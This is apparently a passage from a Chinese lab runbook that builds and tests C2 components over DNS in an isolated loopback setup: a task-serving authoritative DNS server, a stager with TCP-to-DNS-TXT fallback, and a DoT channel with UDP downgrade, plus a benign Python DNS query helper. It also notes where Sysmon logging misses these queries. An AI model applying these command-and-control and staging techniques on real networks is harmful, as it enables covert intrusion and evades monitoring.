$RepoRoot = (Get-Location).Path   # 在仓库根目录执行本段
$LabRoot = 'C:\cskf-lab\dns'
foreach ($d in @('aux','61','70_srv','70_cli','62','certs','logs')) {
    New-Item -ItemType Directory -Force -Path (Join-Path $LabRoot $d) | Out-Null
}
# 将 D20 第 5.5.1 节脚本另存为 $LabRoot\aux\extract_card_blocks.py（UTF-8 无 BOM）后执行：
$Ex = Join-Path $LabRoot 'aux\extract_card_blocks.py'
$C2 = Join-Path $RepoRoot '知识库\网络流量\控制通道与远程任务\代码卡'
python -B $Ex (Join-Path $C2 'transport\DNS权威服务端编解码.md') 'DNS权威服务端编解码.go' (Join-Path $LabRoot '61\DNS权威服务端编解码.go')
python -B $Ex (Join-Path $C2 'transport\TCP与DNS_stager拉取.md') 'TCP与DNS_stager拉取.go' (Join-Path $LabRoot '70_srv\TCP与DNS_stager拉取.go')
Copy-Item (Join-Path $LabRoot '70_srv\TCP与DNS_stager拉取.go') (Join-Path $LabRoot '70_cli\TCP与DNS_stager拉取.go')
python -B $Ex (Join-Path $C2 'transport\DoT客户端通道.md') 'DoT客户端通道.go' (Join-Path $LabRoot '62\DoT客户端通道.go')
```

预期判据：4 次提取脚本退出码均为 0；对应 4 个 `.go` 文件存在且非空。若报 `incomplete segments` 或 `duplicate segment`，停止操作并打开对应卡用 `kb.py show` 检查分段标题，不手工删掉报错凑文件。

### 5.2 路径 A：构建并自检卡 61（DNS 权威服务端）

61 依赖第三方模块 `github.com/miekg/dns` v1.1.x。**离线铁律**：先在隔离靶场确认本地 Go module cache（或预先准备好的 `vendor/` 目录）里已有 v1.1.x 模块与 `go.sum` 条目；绝不在无网靶场现场 `go get` 到一半失败后改用未核对版本硬拼。

```bash
# 构建与校验：在隔离 Linux 靶场（或安装 Go 的隔离 Windows bash）中执行
cd "$LAB_ROOT/61"
# go.mod：声明 module cskf-lab，并把 require 锁定到本地缓存中实际存在的 v1.1.x 精确版本（示例 v1.1.68 须与缓存一致）
# 若缓存目录位于标准 GOPATH/pkg/mod/cache/download，GOPROXY=off 可阻止任何联网尝试。
export GOPROXY=off GOFLAGS=-mod=mod
if [ ! -f go.mod ]; then go mod init cskf-lab; fi
# 查询本地缓存中已有的 miekg/dns 版本（只读目录列举，不联网）
ls "$(go env GOMODCACHE)/github.com/miekg/" 2>/dev/null || echo 'miekg/dns NOT in local module cache'
# 确认本地缓存版本后取消下一行注释并把版本号替换为缓存中实际存在的版本：
# go mod edit -require=github.com/miekg/dns@<本地缓存版本>
# go mod tidy 在 GOPROXY=off 下只用本地缓存；若缺 go.sum 哈希且缓存 zip 完整，GOPROXY=off GONOSUMDB=* 仍可能校验 sumdb 缓存——
# 离线机器应预先准备完整 vendor 目录（推荐：在联网准备机 GOPROXY 拉取 v1.1.x 后 go mod vendor，连同 vendor/ 离线拷贝进靶场）。
go build -mod=vendor -o dns61 ./DNS权威服务端编解码.go   # 有 vendor/ 时优先用 -mod=vendor，无需 go.sum 网络验证
./dns61 --selftest
```

若靶场已具备可用的本地模块缓存（`go build` 不带 `-mod=vendor` 也可成功），用卡内标准构建命令 `go build -o dns61 DNS权威服务端编解码.go`（Linux）或 `go build -o dns61.exe DNS权威服务端编解码.go`（Windows）替代最后一行的 vendor 构建即可。两种方式的验收判据相同：

- `--selftest` 退出码 `0`，`stdout` 输出以 `selftest ok:` 开头且含 `no_bind=1`；`stderr` 每行均为合法 JSON（可用 `jq -c .` 逐行解析验证）。
- 若 `ls` 显示本地既无 `vendor/` 也无 `miekg/dns` 缓存：**停止 61 构建并记录环境缺口**，先跳过路径 A（仍可做路径 B、C，它们都是纯标准库、零第三方依赖），不要为了跑通去改卡内代码删依赖。

### 5.3 路径 A 联调：启动 61 并验证 TXT/A/AAAA、TC 与缓存

把第 5.7 节的自写辅助器保存为 `$LAB_ROOT/aux/dns_lab_query.py`（UTF-8 无 BOM）。先准备固定测试任务文件（**不要**用 PowerShell `Set-Content`/`Out-File` 默认写法写无换行测试文件，以免尾部换行混入载荷改变哈希与 base32）：

```bash
# 准备：无换行二进制任务与上行文件，长度用 Python 直接打印避免心算错误
# 在 bash 中直接用环境变量 LAB_ROOT 写精确字节（无尾随换行）：
python3 - <<'PY'
import os
from pathlib import Path
root = Path(os.environ['LAB_ROOT']) / '61'
(root / 'task.bin').write_bytes(b'CSKF-DNS-TASK-01')       # 16 字节
(root / 'up.bin').write_bytes(bytes(range(1, 65)))          # 64 字节确定性上行视图
(root / 'task_big.bin').write_bytes(bytes((i * 13) % 251 for i in range(380)))  # base32 后 608 字符 >255×1 且 <1024
PY
cd "$LAB_ROOT/61"
# 后台启动 61：监听 127.0.0.1:5353（UDP+TCP），域 lab.test，TTL 60；保存 PID 到 logs/61.pid
./dns61 --dns-domain lab.test --dns-bind-ip 127.0.0.1 --dns-port 5353 \
  --task-file ./task.bin --upstream-file ./up.bin --log-level DEBUG \
  1>"$LAB_ROOT/logs/61.stdout" 2>"$LAB_ROOT/logs/61.jsonl" &
echo $! > "$LAB_ROOT/logs/61.pid"
sleep 1
# 只读确认 5353 已监听且 PID 存在
kill -0 "$(cat "$LAB_ROOT/logs/61.pid")" && ss -lnup | grep ':5353'
```

Windows PowerShell 启动等价写法（`dns61.exe` 路径按编译输出）：

```powershell
$LabRoot = 'C:\cskf-lab\dns'
Set-Location (Join-Path $LabRoot '61')
# 用 .NET 写入精确字节，避免 BOM 或 CRLF 污染任务文件
[IO.File]::WriteAllBytes((Join-Path $LabRoot '61\task.bin'), [Text.Encoding]::ASCII.GetBytes('CSKF-DNS-TASK-01'))
[IO.File]::WriteAllBytes((Join-Path $LabRoot '61\up.bin'), [byte[]](1..64))
[IO.File]::WriteAllBytes((Join-Path $LabRoot '61\task_big.bin'), [byte[]](0..379 | ForEach-Object { [byte](($_ * 13) % 251) }))
$p = Start-Process -FilePath '.\dns61.exe' -WorkingDirectory (Get-Location).Path `
  -ArgumentList '--dns-domain','lab.test','--dns-bind-ip','127.0.0.1','--dns-port','5353','--task-file','./task.bin','--upstream-file','./up.bin','--log-level','DEBUG' `
  -RedirectStandardOutput (Join-Path $LabRoot 'logs\61.stdout') -RedirectStandardError (Join-Path $LabRoot 'logs\61.jsonl') -PassThru
$p.Id | Set-Content (Join-Path $LabRoot 'logs\61.pid.txt') -Encoding ascii
```

核心断言命令（用 Python 计算期望十六进制，再传给辅助器比对；`<SESSION>` 固定为 D02 示例 `a1b2c3d4e5f60718`）：

```bash
# 校验：退出码全部应为 0（每条命令 stdout 最后一行为查询结果 JSON）
Q="python3 -B $LAB_ROOT/aux/dns_lab_query.py --server 127.0.0.1 --port 5353"
TASK_HEX=$(python3 -c "print(b'CSKF-DNS-TASK-01'.hex())")
$Q --name "1.a1b2c3d4e5f60718.lab.test" --qtype TXT --expect-rcode 0 --expect-ttl 60 --expect-hex "$TASK_HEX"
$Q --name "7.a1b2c3d4e5f60718.lab.test" --qtype A --expect-rcode 0 --expect-ttl 60
$Q --name "7.a1b2c3d4e5f60718.lab.test" --qtype AAAA --expect-rcode 0 --expect-ttl 60
# 负向：session 非 16 位 hex 或越权后缀 → NXDOMAIN（rcode=3），服务进程不退出
$Q --name "1.nothex.lab.test" --qtype TXT --expect-rcode 3
# 负向：不支持的 QTYPE（如 MX，脚本外也可用 dig -t MX 测；此处用越界/大文件触发 SERVFAIL 见下）
# 重传缓存：同一 (session, seq, qtype) 连查两次，两次 TXT 解码一致，且 stderr 日志出现 dns.cache.hit
$Q --name "3.a1b2c3d4e5f60718.lab.test" --qtype TXT --expect-hex "$TASK_HEX" > "$LAB_ROOT/logs/cache1.json"
$Q --name "3.a1b2c3d4e5f60718.lab.test" --qtype TXT --expect-hex "$TASK_HEX" > "$LAB_ROOT/logs/cache2.json"
grep -q '"event": *"dns.cache.hit"' "$LAB_ROOT/logs/61.jsonl" || grep -q 'dns.cache.hit' "$LAB_ROOT/logs/61.jsonl"
# A 记录的 4 字节来自 up.bin 前 4 字节 01 02 03 04（卡 61 卡头约定 A/AAAA 为本地预置上行字节视图）：
$Q --name "8.a1b2c3d4e5f60718.lab.test" --qtype A --expect-hex "01020304"
```

若系统装有 BIND `dig`（可选，不作为依赖），也可做等价只读交叉观察：`dig @127.0.0.1 -p 5353 1.a1b2c3d4e5f60718.lab.test TXT +noedns`（预期 `status: NOERROR`、`aa` 标志、TTL `60`、TXT 为分段字符串）与 `dig @127.0.0.1 -p 5353 1.nothex.lab.test TXT +noedns`（预期 `status: NXDOMAIN`）。

TC 截断与 TCP 回取断言（`task_big.bin` 编码后 608 字符、TXT RDATA 约 611 字节，小于默认 `MAX_TXT_BYTES=1024` 但超过无 EDNS0 的 UDP 512 字节基线）：

```bash
# 1) 重启 61 改用 task_big.bin（先只停上一步记录的 61 PID，并确认退出）
kill -INT "$(cat "$LAB_ROOT/logs/61.pid")" 2>/dev/null || true
sleep 1
cd "$LAB_ROOT/61"
./dns61 --dns-domain lab.test --dns-bind-ip 127.0.0.1 --dns-port 5353 \
  --task-file ./task_big.bin --max-txt-bytes 1024 --log-level DEBUG \
  1>"$LAB_ROOT/logs/61big.stdout" 2>"$LAB_ROOT/logs/61big.jsonl" &
echo $! > "$LAB_ROOT/logs/61.pid"
sleep 1
# 2) 只看 UDP TC 截断响应：加 --no-follow-tc，断言 rcode=0 且输出 JSON 含 "tc": true（此时 ANCOUNT=0，不要传 --expect-ttl）
Q="python3 -B $LAB_ROOT/aux/dns_lab_query.py --server 127.0.0.1 --port 5353"
$Q --name "2.a1b2c3d4e5f60718.lab.test" --qtype TXT --no-follow-tc --expect-rcode 0 | tee "$LAB_ROOT/logs/tc_only.json"
grep -q '"tc": true' "$LAB_ROOT/logs/tc_only.json"
# 3) 默认自动跟随 TC 改走 TCP 5353 取完整应答：解码后必须等于 task_big.bin 的完整 380 字节，且 TTL=60
BIG_HEX=$(python3 -c "print(open('task_big.bin','rb').read().hex())")
$Q --name "2.a1b2c3d4e5f60718.lab.test" --qtype TXT --expect-rcode 0 --expect-ttl 60 --expect-hex "$BIG_HEX"
# 4) 帧上限负向：另用 --max-txt-bytes 64 启动新实例（先停旧实例），超长 TXT 不截断任务而是回 SERVFAIL（rcode=2），进程继续存活
#    重启参数把上面 --max-txt-bytes 1024 改为 --max-txt-bytes 64，然后执行：
$Q --name "2.a1b2c3d4e5f60718.lab.test" --qtype TXT --expect-rcode 2
kill -0 "$(cat "$LAB_ROOT/logs/61.pid")"   # 预期仍存活（SERVFAIL 是会话应答，不是服务端崩溃）
```

`tc_only.json` 那条命令在脚本自动跟随 TCP 前已经独立断言了 UDP `tc: true`；如果你想把 JSON 同时落盘又保持断言退出码，注意管道右侧是 `tee` 时 bash 默认 `$?` 为 `tee` 的退出码——正式判定时加 `set -o pipefail` 或分两步重定向文件后 `grep`（上面命令在生产判定时应加 `set -o pipefail`，第 7 节验收表按 `pipefail` 口径判定）。

### 5.4 路径 B：卡 70 纯 DNS TXT 回退闭环（客户端与服务端同源）

卡 70 使用 Go 纯标准库，无第三方模块；客户端 DNS 查询通过自定义 `Dial` 直连 `<STAGING_HOST>:53`（固定端口 53，不能改为高端口，且服务端 `net.ListenPacket("udp", ...)` 固定绑 UDP 53）。这是本配方**唯一必须绑定 UDP 53** 的必选卡：

- Windows 靶机：在隔离测试 VM 上用**管理员 PowerShell** 启动服务端（客户端可用普通权限）；确认本机没有 `dns` 服务占用 53。
- Linux 靶机两种任选其一：
  - 用 root 在隔离 VM 直接启动服务端；或
  - 非特权方案：在同一网络命名空间内跑服务端与客户端 `sudo unshare -n -- bash` 后先 `ip link set lo up`（命名空间内 `127.0.0.1` 回环独立，不占用宿主机 53，也不改宿主机 `resolv.conf`）。用 `unshare` 时服务端和客户端必须在**同一个** shell/命名空间内运行。

步骤（以 bash 语法描述路径，`./stager-lab` 在 Windows 编译为 `stager-lab.exe`）：

```bash
# 构建：纯标准库，无需 go.mod 第三方依赖（在临时目录初始化本地 module 或直接单文件 go build）
cd "$LAB_ROOT/70_srv" && go build -o stager-lab ./TCP与DNS_stager拉取.go
cd "$LAB_ROOT/70_cli" && go build -o stager-lab ./TCP与DNS_stager拉取.go

# 校验：两端各做一次离线自检（不绑端口、不发包、不写文件）
"$LAB_ROOT/70_srv/stager-lab" --selftest
"$LAB_ROOT/70_cli/stager-lab" --selftest

# 准备服务端源载荷（4096 字节确定性测试字节，非可执行载荷）与客户端独立输出目录
python3 - <<'PY'
import os
from pathlib import Path
root = Path(os.environ['LAB_ROOT'])
(root / '70_srv' / 'stage_src.bin').write_bytes(bytes((i * 7) % 256 for i in range(4096)))
PY

# 启动服务端（管理员或命名空间内；服务端启动时一次性读入源文件到内存，同时绑 TCP 9443 和 UDP 53）
cd "$LAB_ROOT/70_srv"
./stager-lab --role server --staging-host 127.0.0.1 --staging-port 9443 \
  --stage-zone stage.lab.test --stage2-path ./stage_src.bin --log-level DEBUG \
  1>"$LAB_ROOT/logs/70srv.stdout" 2>"$LAB_ROOT/logs/70srv.jsonl" &
echo $! > "$LAB_ROOT/logs/70srv.pid"
sleep 1

# 1) TCP 正常通道拉取：客户端 --stage2-path 指向自己的目录，避免覆盖服务端源文件
cd "$LAB_ROOT/70_cli"
./stager-lab --role client --staging-host 127.0.0.1 --staging-port 9443 \
  --stage-zone stage.lab.test --stage2-path ./out/pull_tcp.bin 2>"$LAB_ROOT/logs/70tcp.jsonl"

# 2) 强制 TCP 失败回退纯 DNS：把客户端 --staging-port 指向无人监听的 19443（连接立即被拒，触发 WARN tcp.failed），
#    服务端 TCP 9443 与 UDP 53 保持正常监听；客户端随后查 s<seq>.stage.lab.test TXT 重组 4096 字节
./stager-lab --role client --staging-host 127.0.0.1 --staging-port 19443 \
  --stage-zone stage.lab.test --stage2-path ./out/pull_dns.bin --dns-timeout-ms 1000 \
  2>"$LAB_ROOT/logs/70dns.jsonl"

# 3) 可观察判据：sha256sum 三者完全一致，且两个输出文件大小均为 4096
sha256sum "$LAB_ROOT/70_srv/stage_src.bin" ./out/pull_tcp.bin ./out/pull_dns.bin
```

预期成功判据（全部满足才算路径 B 通过）：

1. 两次 `--selftest` 均退出 0，stdout 含 `selftest ok:` 与 `no_bind=1`。
2. TCP 正常拉取：客户端退出码 `0`，stdout 含精确文本 `stage2 bytes written: 4096 via tcp`；`./out/pull_tcp.bin` 存在且 SHA-256 等于 `stage_src.bin`。
3. DNS 回退拉取：客户端退出码 `0`，stdout 含精确文本 `stage2 bytes written: 4096 via dns`；stderr JSONL 含 `tcp.failed` 与 `stage2.received`；`./out/pull_dns.bin` 的 SHA-256 与源文件一致（逐字节相等，不只是文件大小一致）。
4. 遥测补充：Windows 上 Go 纯 Go Resolver 直连 UDP 53 不经 `DnsQuery` API，**Sysmon 22 可能不记录**本次查询（卡 70 正文已明确此覆盖边界）；应看 Sysmon 3/1 或 Zeek `dns.log`/`conn.log` 与网卡抓包。不要把「Sysmon 22 没日志」误判成「DNS 回退没发生」——文件字节与 `via dns` stdout 才是直接判据。

### 5.5 路径 C：卡 62 DoT 与明文 UDP 回退（自签证书闭环与降级分支）

62 也是纯标准库单文件，用第 4.3 节生成的证书。为避开 Linux 非特权绑定 853 限制，本配方统一用 `--dot-port 1853`；UDP 回退模拟端用 `--dns-server 127.0.0.1:5354` 避开 UDP 53 权限问题（62 的 `<DNS_SERVER>` 明确支持 `ip[:port]`，服务端与回退客户端都用这一规范后的地址）。

```bash
# 构建与离线自检：client 自检读 <TLS_CA>；server 自检核对证书/私钥匹配与 SAN=<DOT_HOST>
cd "$LAB_ROOT/62"
go build -o dot62 ./DoT客户端通道.go
./dot62 --selftest --mode server --dot-host 127.0.0.1 --dot-port 1853 \
  --tls-ca ./certs/ca.crt --tls-cert ./certs/server.crt --tls-key ./certs/server.key  # 若证书在 ../certs 则按相对路径改
# 上面路径以 $LAB_ROOT/certs 为准，稳妥写法统一用绝对路径：
CA="$LAB_ROOT/certs/ca.crt"; SC="$LAB_ROOT/certs/server.crt"; SK="$LAB_ROOT/certs/server.key"
./dot62 --selftest --mode server --dot-host 127.0.0.1 --dot-port 1853 --tls-ca "$CA" --tls-cert "$SC" --tls-key "$SK"
./dot62 --selftest --mode client --dot-host 127.0.0.1 --dot-port 1853 --domain lab.test --tls-ca "$CA" --dns-server 127.0.0.1:5354
./dot62 --selftest --mode udp --dns-server 127.0.0.1:5354 --domain lab.test
```

三种自检均预期退出 0（输出 `selftest ok` / D02 日志 `selftest.ok`），不打开套接字。随后依次做三组在线对照：

1. **DoT 正常查询与空闲重连**（启动 server 于后台，跑 client 后停 server）：

```bash
cd "$LAB_ROOT/62"
CA="$LAB_ROOT/certs/ca.crt"; SC="$LAB_ROOT/certs/server.crt"; SK="$LAB_ROOT/certs/server.key"
./dot62 --mode server --dot-host 127.0.0.1 --dot-port 1853 --domain lab.test \
  --tls-ca "$CA" --tls-cert "$SC" --tls-key "$SK" \
  2>"$LAB_ROOT/logs/62srv.jsonl" &
echo $! > "$LAB_ROOT/logs/62srv.pid"
sleep 1
# A) 常规两轮 A+TXT 查询：预期退出 0，日志出现 dot.conn.ready 与 dot.query.recv
./dot62 --mode client --dot-host 127.0.0.1 --dot-port 1853 --domain lab.test \
  --tls-ca "$CA" --rounds 2 --qtype both 2>"$LAB_ROOT/logs/62client_ok.jsonl"
# B) 空闲关闭重连：--dot-idle-s 1 且 --gap-ms 1200，两次查询间隔超过 1 秒空闲阈值 → 日志出现 dot.conn.idle_close 后再次 dot.conn.ready
./dot62 --mode client --dot-host 127.0.0.1 --dot-port 1853 --domain lab.test \
  --tls-ca "$CA" --dot-idle-s 1 --gap-ms 1200 --rounds 2 --qtype TXT 2>"$LAB_ROOT/logs/62idle.jsonl"
# 停服务端：Linux 用 SIGINT 可看到优雅关停 server.stop；Windows 若用 Stop-Process 强杀则无优雅日志（端口随进程退出释放即可）
kill -INT "$(cat "$LAB_ROOT/logs/62srv.pid")" 2>/dev/null || true
```

判据：A 退出码 0；B 退出码 0 且 `62idle.jsonl` 同时包含 `dot.conn.idle_close` 与两次（或多次）`dot.conn.ready`。卡 62 服务端固定返回 TXT `cskf-lab-dot-ok` 与 A `127.0.0.1`，这是传输与降级演示，不代表拿到了任何 C2 任务。

2. **DoT 不可达 → 粘性回退明文 UDP（非 strict 成功 vs `--strict` 失败）**：

```bash
# 先启动明文 UDP 回退模拟端（监听 127.0.0.1:5354，普通用户权限即可）
cd "$LAB_ROOT/62"
./dot62 --mode udp --dns-server 127.0.0.1:5354 --domain lab.test 2>"$LAB_ROOT/logs/62udp.jsonl" &
echo $! > "$LAB_ROOT/logs/62udp.pid"
sleep 1
# 客户端 --dot-port 指向无监听的 18530（TCP 连接被拒，属 E_NET 类）：非 strict 应回退成功退出 0
./dot62 --mode client --dot-host 127.0.0.1 --dot-port 18530 --domain lab.test \
  --tls-ca "$CA" --dns-server 127.0.0.1:5354 --rounds 2 --qtype TXT 2>"$LAB_ROOT/logs/62fb_nonstrict.jsonl"
echo "non-strict rc=$?"
# 同样场景加 --strict：降级虽成功但按最近 DoT 失败短码（E_NET）返回非零，预期退出码 2
./dot62 --mode client --dot-host 127.0.0.1 --dot-port 18530 --domain lab.test \
  --tls-ca "$CA" --dns-server 127.0.0.1:5354 --rounds 1 --qtype TXT --strict 2>"$LAB_ROOT/logs/62fb_strict.jsonl"
echo "strict rc=$?"
```

判据：非 strict `rc=0`，`62fb_nonstrict.jsonl` 同时含 `dot.downgrade` 与 `dns.fallback.used`；strict `rc=2`（若把不可达换成后续证书不匹配实验则 strict `rc=3`），`62udp.jsonl` 有服务端收到的 UDP 查询记录。

3. **证书/SAN 不匹配触发证书类降级（可选负向）**：另生成一份测试 CA2（重复第 4.3 节第 1 步到子目录 `certs2`），客户端把 `--tls-ca` 指向 `certs2/ca.crt`（只信任 CA2，服务端证书由 CA 签发），此时 TLS 握手证书链校验失败记 `E_VERIFY`：非 strict 回退成功退出 0，加 `--strict` 退出码 **3**。这证明客户端没有跳过证书校验。

### 5.6 可选对照：卡 12、卡 04 与卡 96 离线自检（不与上面端口混用）

1. **卡 12（Windows MSVC 环境）**：用 D20 第 5.5.1 节脚本提取 `DNSDoHTunnel.cpp`（文件名匹配 `DNSDoHTunnel.cpp`），在 VS 2022 x64 Native Tools 命令提示符执行：
   - 构建：`cl /nologo /EHsc /std:c++17 /utf-8 DNSDoHTunnel.cpp dnsapi.lib winhttp.lib ws2_32.lib crypt32.lib bcrypt.lib`
   - 校验：`./DNSDoHTunnel.exe --selftest` → 预期 stdout 精确含 `SELFTEST OK (118 checks, 0 failed)`，退出码 0；该自检不查询系统 DNS、不发网络包。MinGW-w64 语法预检用 `g++ -std=c++17 -Wall -Wextra -fsyntax-only DNSDoHTunnel.cpp`（卡内记录仅 5 条 `#pragma comment` 的 `unknown pragmas` 警告）。
2. **卡 04（离线 Sliver DNS 编码辅助单元）**：把卡 04「独立校验单元」小节的 Go 代码块另存为 `dnscheck.go`（该卡是独立校验单元，不带 16 段连续标注，按 D20 正则不会被当作多段源码，直接复制该小节代码块即可），依次执行 `gofmt -l dnscheck.go`（预期无输出）、`go vet dnscheck.go`、`go build -o <临时目录>/dnscheck dnscheck.go` 与运行 `<临时目录>/dnscheck`（若该辅助器支持参数，先 `--help` 查看；卡内写明作者侧运行全部 PASS、退出码 0）。只证明编码/分片辅助逻辑，不代表 Sliver teamserver 已联调。
3. **卡 96（混合模式参考，非纯 DNS 结果闭环）**：在 Linux 隔离靶场且本地模块缓存有 `golang.org/x/net` v0.33.0 时，按卡内 `go build` 生成 `dc2server` 后：
   - `CSKF_AUTH_TOKEN=$(openssl rand -hex 16) ./dc2server --selftest` → 预期末行含 `selftest ok:` 与 `no_network=1`，退出 0；
   - 同样带 `CSKF_AUTH_TOKEN` 环境变量运行 `./dc2server --labcheck` → 预期 stdout 含 `labcheck ok: dns_chunk_types=TXT/A/AAAA http_result=1 paired=1`，退出 0，回环临时监听随即关闭。
   - 再次强调：96 的 `<seq>` 标签编码与 61 不同（16/21 字节数据上限的 `DNSMessage` 紧凑二进制 base32 vs 61 的十进制序号），且结果入库经 HTTPS `POST /result`，所以 96 只作「DNS+HTTPS 混合架构对照」，**不计入纯 DNS 闭环通过条件**。

### 5.7 自写 DNS 断言辅助器 `dns_lab_query.py`（本配方胶水工具，非 R-C2X 卡）

用途：在没有 `dig` 的 Windows/Linux 靶机上用 Python 标准库直连权威 IP 端口发 A/TXT/AAAA 查询，UDP 应答带 `TC=1` 时按默认行为自动改走 TCP（可用 `--no-follow-tc` 只看截断响应），并把结果与 `--expect-rcode` / `--expect-ttl` / `--expect-hex` 比对给出确定退出码。它不做域名递归解析、不读系统 DNS 配置、不写文件，也不解析 D03 任务信封。

```bash
# dns_lab_query.py — 隔离靶场自写 DNS 查询与断言辅助器（Python 3.11+ 仅标准库，UTF-8 无 BOM）
# 用途：向 --server --port 指定的靶场 DNS 服务发 A/TXT/AAAA 查询；UDP 应答置 TC 位时按 --follow-tc 改走 TCP。
# 输出：stdout 单行 JSON（rcode、tc、transport、ttls、txt/a/aaaa 内容与 base32 解码结果），不打印私钥与令牌。
# 退出码：0 查询与断言通过；1 参数错误；2 网络/超时/报文解析错误；3 断言不符；--selftest 仅做内存自检、不开套接字。
import argparse
import base64
import json
import os
import socket
import struct
import sys


def enc_name(name: str) -> bytes:
    # 去掉结尾根点；每个标签 1–63 字节，整名含长度字节与根字节不超过 255 字节（RFC 1035 §3.1）。
    clean = name.rstrip('.')
    if not clean:
        raise ValueError('empty domain name')
    wire = b''.join(bytes([len(l.encode('ascii'))]) + l.encode('ascii')
                    for l in clean.split('.') if l)
    labels = clean.split('.')
    if any(not l or len(l.encode('ascii')) > 63 for l in labels):
        raise ValueError('label length must be 1..63')
    if len(wire) + 1 > 255:
        raise ValueError('wire name exceeds 255 bytes')
    return wire + b'\x00'


def build_query(qid: int, name: str, qtype: int, edns_size: int = 0) -> bytes:
    # QR=0、RD=1；ARCOUNT 在启用 EDNS0 时置 1 并附根名 OPT RR（TYPE=41）。
    ar = 1 if edns_size else 0
    pkt = struct.pack('!HHHHHH', qid, 0x0100, 1, 0, 0, ar) + enc_name(name) + struct.pack('!HH', qtype, 1)
    if edns_size:
        pkt += b'\x00' + struct.pack('!HHIH', 41, edns_size, 0, 0)
    return pkt


def skip_name(buf: bytes, off: int) -> int:
    # 同时处理普通标签序列与 0xC0 压缩指针；指针指向位置不在此函数展开，由调用方保证偏移不越界。
    while True:
        if off >= len(buf):
            raise ValueError('name offset out of range')
        b = buf[off]
        if b == 0:
            return off + 1
        if (b & 0xC0) == 0xC0:
            if off + 1 >= len(buf):
                raise ValueError('truncated compression pointer')
            return off + 2
        if (b & 0xC0) != 0 or b > 63:
            raise ValueError('invalid label length byte')
        off += 1 + b


def parse_resp(buf: bytes, qid: int) -> dict:
    # 校验事务 ID 与 QR=1；按 ANCOUNT 逐条跳过名称、读 RR 固定头并切出 RDATA。
    if len(buf) < 12:
        raise ValueError('response shorter than DNS header')
    rid, flags, qd, an, _, _ = struct.unpack('!HHHHHH', buf[:12])
    if rid != qid or not (flags & 0x8000):
        raise ValueError('transaction ID mismatch or QR bit not set')
    off = 12
    for _ in range(qd):
        off = skip_name(buf, off) + 4
    answers = []
    for _ in range(an):
        off = skip_name(buf, off)
        if off + 10 > len(buf):
            raise ValueError('truncated RR header')
        rtype, rclass, ttl, rdlen = struct.unpack('!HHIH', buf[off:off + 10])
        off += 10
        if off + rdlen > len(buf):
            raise ValueError('truncated RDATA')
        rdata = buf[off:off + rdlen]
        off += rdlen
        answers.append((rtype, rclass, ttl, rdata))
    txt_items, a_items, aaaa_items, ttls = [], [], [], []
    for rtype, _, ttl, rdata in answers:
        ttls.append(ttl)
        if rtype == 16:  # TXT：一条 RR 内的多个 character-string 按序拼接（对应卡 61 多串分片）
            pos, parts = 0, []
            while pos < len(rdata):
                n = rdata[pos]
                pos += 1
                if pos + n > len(rdata):
                    raise ValueError('truncated TXT character-string')
                parts.append(rdata[pos:pos + n])
                pos += n
            txt_items.append(b''.join(parts))
        elif rtype == 1 and len(rdata) == 4:
            a_items.append(rdata.hex())
        elif rtype == 28 and len(rdata) == 16:
            aaaa_items.append(rdata.hex())
    decoded_hex = ''
    b32_err = ''
    if txt_items:
        try:
            s = txt_items[0].decode('ascii').strip()
            padded = s + '=' * ((8 - len(s) % 8) % 8)
            decoded_hex = base64.b32decode(padded).hex()
        except (UnicodeDecodeError, ValueError) as exc:
            b32_err = str(exc)
    return {
        'rcode': flags & 0x000F, 'tc': bool(flags & 0x0200), 'ancount': an,
        'ttls': ttls, 'txt_items_hex': [x.hex() for x in txt_items],
        'txt_b32_decoded_hex': decoded_hex, 'txt_b32_error': b32_err,
        'a_items': a_items, 'aaaa_items': aaaa_items,
    }


def recv_exact(conn: socket.socket, n: int) -> bytes:
    # TCP 字节流可能分段到达，循环读满 n 字节再返回。
    chunks, got = [], 0
    while got < n:
        part = conn.recv(n - got)
        if not part:
            raise ValueError('unexpected EOF on TCP DNS')
        chunks.append(part)
        got += len(part)
    return b''.join(chunks)


def query(server: str, port: int, name: str, qtype: int, timeout: float, edns: int, follow_tc: bool) -> dict:
    qid = int.from_bytes(os.urandom(2), 'big')  # 每次随机事务 ID，避免缓存/混杂应答串扰
    pkt = build_query(qid, name, qtype, edns)
    udp_tc = False
    transport = 'udp'
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as sock:
        sock.settimeout(timeout)
        sock.sendto(pkt, (server, port))
        buf, _ = sock.recvfrom(65535)
    res = parse_resp(buf, qid)
    if res['tc']:
        udp_tc = True
        if follow_tc:
            transport = 'tcp'
            with socket.create_connection((server, port), timeout=timeout) as conn:
                conn.settimeout(timeout)
                conn.sendall(struct.pack('!H', len(pkt)) + pkt)
                (msg_len,) = struct.unpack('!H', recv_exact(conn, 2))
                buf = recv_exact(conn, msg_len)
            res = parse_resp(buf, qid)
    res.update({'qname': name, 'qtype': qtype, 'transport': transport, 'udp_tc': udp_tc})
    return res


def selftest() -> int:
    # 纯内存构造一条压缩指针 + 双 TXT 串应答与一条超长标签反例，验证解析器与编码器。
    qname = enc_name('1.a1b2c3d4e5f60718.lab.test')
    payload = b'CSKF-DNS-TASK-01'
    b32 = base64.b32encode(payload).decode('ascii').rstrip('=')
    # 把 base32 串按 10 字节切成两个 TXT character-string，模拟卡 61 单 RR 多串拼接。
    cuts = [b32[i:i + 10] for i in range(0, len(b32), 10)]
    raw_s = b''.join(bytes([len(s)]) + s.encode('ascii') for s in cuts)
    resp = struct.pack('!HHHHHH', 0x1234, 0x8400, 1, 1, 0, 0) + qname + struct.pack('!HH', 16, 1)
    resp += b'\xc0\x0c' + struct.pack('!HHIH', 16, 1, 60, len(raw_s)) + raw_s
    r = parse_resp(resp, 0x1234)
    assert r['rcode'] == 0 and r['ttls'] == [60] and len(cuts) > 1
    assert bytes.fromhex(r['txt_b32_decoded_hex']) == payload
    try:
        enc_name('a' * 64 + '.lab.test')
        raise AssertionError('64-byte label must fail')
    except ValueError:
        pass
    print('selftest ok: dns_query_parse no_socket=1')
    return 0


def main() -> int:
    p = argparse.ArgumentParser(description='Lab-only DNS TXT/A/AAAA query and assertion helper')
    p.add_argument('--selftest', action='store_true', help='in-memory parser selftest only; no socket')
    p.add_argument('--server', default='127.0.0.1')
    p.add_argument('--port', type=int, default=5353)
    p.add_argument('--name', default='1.a1b2c3d4e5f60718.lab.test')
    p.add_argument('--qtype', choices=['TXT', 'A', 'AAAA'], default='TXT')
    p.add_argument('--timeout', type=float, default=3.0)
    p.add_argument('--edns', type=int, default=0, help='0 disables EDNS0; else advertise UDP size')
    p.add_argument('--no-follow-tc', dest='follow_tc', action='store_false')
    p.add_argument('--expect-rcode', type=int, default=None)
